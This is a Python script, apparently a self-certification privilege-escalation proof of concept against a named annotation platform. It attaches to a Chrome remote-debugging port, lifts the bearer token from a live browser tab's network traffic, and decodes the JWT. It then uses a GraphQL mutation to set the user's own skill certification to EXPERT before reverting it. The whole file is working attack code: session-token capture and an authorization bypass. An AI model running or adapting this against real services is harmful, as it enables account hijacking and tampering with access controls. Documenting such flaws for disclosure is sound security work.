"""Self-certification escalation proof (reversible):
read own Juno skill -> ASSIGN certification=EXPERT -> read back ->
ASSIGN certification=NONE (revert) -> read back."""
import json, time, urllib.request, urllib.error, sys, base64
sys.stdout.reconfigure(encoding='utf-8')
import websocket

BASE = "http://127.0.0.1:9222"

def get(url, timeout=15):
    return urllib.request.urlopen(url, timeout=timeout).read()

targets = json.loads(get(BASE + "/json/list"))
mine = [t for t in targets if t.get("type") == "page" and "starshot.scilliance.com" in (t.get("url") or "")]
assert mine, "no tab"
ws = websocket.create_connection(mine[0]["webSocketDebuggerUrl"], timeout=10)
ws.settimeout(1)
tok = ""

def pump(seconds):
    end = time.time() + seconds
    while time.time() < end:
        try: raw = ws.recv()
        except websocket.WebSocketTimeoutException: continue
        except Exception: break
        try: msg = json.loads(raw)
        except Exception: continue
        yield msg

def grab(seconds):
    global tok
    end = time.time() + seconds
    while time.time() < end and not tok:
        for m in pump(1):
            if m.get("method") == "Network.requestWillBeSent":
                req = (m.get("params") or {}).get("request") or {}
                for k, v in (req.get("headers") or {}).items():
                    if k.lower() == "authorization" and v.lower().startswith("bearer "):
                        tok = v[7:]
        if tok: break

def send(method, params, ident):
    ws.send(json.dumps({"id": ident, "method": method, "params": params}))

send("Network.enable", {}, 1)
grab(30)
if not tok:
    send("Runtime.enable", {}, 10)
    send("Runtime.evaluate", {"expression": "location.href='https://starshot.scilliance.com/'", "returnByValue": True}, 101)
    end = time.time() + 3
    while time.time() < end:
        for m in pump(1): pass
        break
    send("Network.enable", {}, 2)
    grab(25)
ws.close()
assert tok, "no token"

def b64d(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
sub = b64d(tok.split(".")[1]).get("sub")
print("sub:", sub, "exp-in:", b64d(tok.split(".")[1]).get("exp", 0) - int(time.time()), "s", flush=True)
SKILL = "30129"  # acdigital_Juno_ko_KR (your working skill per skill read)

GQL = "https://task-viewer-service.scilliance.com/v0/graphql"

def gql(opname, query, variables=None):
    body = json.dumps({"operationName": opname, "query": query, "variables": variables or {}}).encode()
    r = urllib.request.Request(GQL, data=body, method="POST",
                                 headers={"Content-Type": "application/json", "Authorization": "Bearer " + tok})
    try:
        with urllib.request.urlopen(r, timeout=25) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)[:200]

def read_skill(label):
    q = """query GetAnnotatorAccount($userId: String, $page: Int, $perPage: Int) {
      aamAnnotators(filter: {vendorId: [], skillId: [], status: "", nameContains: "", userId: $userId, sortBy: "", orderBy: "", full: true}, page: $page, perPage: $perPage) {
        accounts { userId skills { skillId skillName value certification } }
      } }"""
    st, t = gql("GetAnnotatorAccount", q, {"userId": sub, "page": 0, "perPage": 1})
    cur = None
    try:
        for s in json.loads(t)["data"]["aamAnnotators"]["accounts"][0]["skills"]:
            if str(s["skillId"]) == SKILL:
                cur = s
    except Exception:
        pass
    print(f"{label}: status={st} skill={cur}", flush=True)
    return cur

def set_cert(cert):
    q = "mutation SkillUpdate($providerId: String, $userId: String, $body: UserSkillUpdateInput!) { aamUserSkillUpdate(providerId: $providerId, userId: $userId, body: $body) { modifiedUsers error { __typename } } }"
    body = {"skillId": SKILL, "mode": "ASSIGN", "certification": cert, "value": 0, "reason": "authz-proof-self-cert"}
    st, t = gql("SkillUpdate", q, {"providerId": "idmsac", "userId": sub, "body": body})
    print(f"set cert={cert} -> {st} : {t[:500]}", flush=True)
    return st, t

before = read_skill("BEFORE")
set_cert("EXPERT")
mid = read_skill("AFTER EXPERT")
set_cert("NONE")
after = read_skill("AFTER REVERT")
print("\nSUMMARY before:", before, "| mid:", mid, "| after:", after, flush=True)
print("DONE")
